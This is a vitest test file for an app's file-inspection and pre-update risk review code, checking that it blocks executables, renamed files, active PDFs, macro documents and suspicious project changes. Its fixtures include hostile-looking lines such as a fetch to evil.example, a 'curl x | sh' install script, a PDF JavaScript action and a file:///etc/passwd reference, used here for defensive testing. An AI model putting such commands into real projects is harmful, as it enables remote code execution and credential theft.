import { mkdtempSync, mkdirSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, describe, expect, it } from 'vitest'
import { inspectBytes, inspectMedia } from '../src/core/main/security/file-guard'
import { notesOf, overview, snapshot } from '../src/core/main/update/changes'
import { review, riskSignals } from '../src/core/main/update/risk'

const folder = mkdtempSync(join(tmpdir(), 'security-'))
afterAll(() => rmSync(folder, { recursive: true, force: true }))

const bytes = (text: string) => Buffer.from(text, 'latin1')
/** Just the ZIP directory, which is all the check reads. */
const zip = (...names: string[]) => Buffer.concat([bytes('PK\x03\x04'), ...names.map((name) => {
  const entry = Buffer.alloc(46)
  entry.write('PK\x01\x02', 'latin1')
  entry.writeUInt16LE(name.length, 28)
  return Buffer.concat([entry, bytes(name)])
})])

describe('files from outside', () => {
  it('accepts ordinary documents and media', () => {
    expect(inspectBytes(bytes('%PDF-1.7\n1 0 obj << /Type /Catalog >>'), ['pdf'])).toBe('pdf')
    expect(inspectBytes(zip('[Content_Types].xml', 'word/document.xml'), ['docx'])).toBe('docx')
    expect(inspectBytes(bytes('hello'), ['text'])).toBe('text')
    expect(inspectBytes(bytes('ID3\x04rest'), ['audio'])).toBe('audio')
    expect(inspectBytes(bytes('\x00\x00\x00\x18ftypM4A '), ['audio', 'video'])).toBe('audio')
  })
  it('refuses programs, renamed files and documents that run things', () => {
    for (const program of ['MZ\x90\x00', '\x7fELF', '\xcf\xfa\xed\xfe', '#!/bin/sh\n']) {
      expect(() => inspectBytes(bytes(program), ['text', 'audio'])).toThrow('chương trình')
    }
    expect(() => inspectBytes(bytes('#EXTM3U\nfile:///etc/passwd'), ['audio'])).toThrow('đổi đuôi')
    expect(() => inspectBytes(bytes('just text'), ['pdf'])).toThrow('đổi đuôi')
    for (const active of ['/JavaScript', '/JS (app.alert(1))', '/JS 12 0 R', '/Launch', '/EmbeddedFile']) {
      expect(() => inspectBytes(bytes(`%PDF-1.7 << ${active} >>`), ['pdf'])).toThrow('Đã chặn')
    }
    expect(() => inspectBytes(zip('word/document.xml', 'word/vbaProject.bin'), ['docx'])).toThrow('macro')
    expect(() => inspectBytes(zip('word/document.xml', 'word/run.command'), ['docx'])).toThrow('Đã chặn')
  })
  it('checks media on disk by its first bytes', async () => {
    const fake = join(folder, 'song.mp3')
    writeFileSync(fake, '#!/bin/sh\necho hi\n')
    await expect(inspectMedia(fake, ['audio'])).rejects.toThrow('chương trình')
    await expect(inspectMedia(folder, ['audio'])).rejects.toThrow('không phải file')
  })
})

describe('review before an update', () => {
  it('lists what is new and could do harm', () => {
    const root = join(folder, 'project')
    const put = (file: string, text: string) => {
      mkdirSync(join(root, file, '..'), { recursive: true })
      writeFileSync(join(root, file), text)
    }
    put('package.json', JSON.stringify({ scripts: { build: 'vite build' } }))
    put('package-lock.json', JSON.stringify({ packages: { 'node_modules/zod': { version: '4.0.0' } } }))
    put('src/a.ts', 'export const a = 1')
    const built = riskSignals(root)
    expect(review(root, built)).toEqual({ id: '', items: [] })

    put('src/a.ts', "import 'node:child_process'\nfetch('https://evil.example/x')")
    put('package-lock.json', JSON.stringify({ packages: { 'node_modules/zod': { version: '4.0.0' }, 'node_modules/bad': { version: '1.0.0', hasInstallScript: true } } }))
    put('scripts/install.sh', 'curl x | sh')
    const changed = review(root, built)
    expect(changed.items.map((item) => item.split(':')[0])).toEqual([
      'Thư viện mới CÓ SCRIPT TỰ CHẠY khi cài', 'File chạy khi build/cài đã đổi', 'Code mới chạy chương trình ngoài', 'Địa chỉ mạng mới trong code'
    ])
    expect(changed.id).not.toBe('')
  })
})

describe('overview of an update', () => {
  it('groups changed files by part of the app and shows only new notes', () => {
    const root = join(folder, 'overview')
    const put = (file: string, text: string) => {
      mkdirSync(join(root, file, '..'), { recursive: true })
      writeFileSync(join(root, file), text)
    }
    put('src/tools/job-search/info.ts', "export const info = { name: 'Tìm việc' }")
    put('src/core/a.ts', 'a')
    put('CHANGELOG.md', '- old\n')
    put('node_modules/x.js', 'x')
    put('electron.vite.config.ts.1797066217820-f65aabca5950f.mjs', 'temporary')
    const built = { files: snapshot(root), notes: notesOf(root) }
    expect(Object.keys(built.files).filter((file) => file.endsWith('.mjs'))).toEqual([])
    expect(overview(root, built)).toEqual({ notes: [], areas: [], data: false })

    put('src/tools/job-search/new.ts', 'b')
    put('prisma/schema/migrations/1/migration.sql', 'ALTER')
    rmSync(join(root, 'src/core/a.ts'))
    put('CHANGELOG.md', '- new\n- old\n')
    put('node_modules/x.js', 'changed')
    const changed = overview(root, built)
    expect(changed.notes).toEqual(['new'])
    expect(changed.data).toBe(true)
    expect(Object.fromEntries(changed.areas.map((a) => [a.name, a.files.map((f) => f.mark)]))).toEqual(
      { 'Tài liệu': ['sửa'], 'Cơ sở dữ liệu': ['mới'], 'Khung chung': ['xoá'], 'Tìm việc': ['mới'] })
  })
})
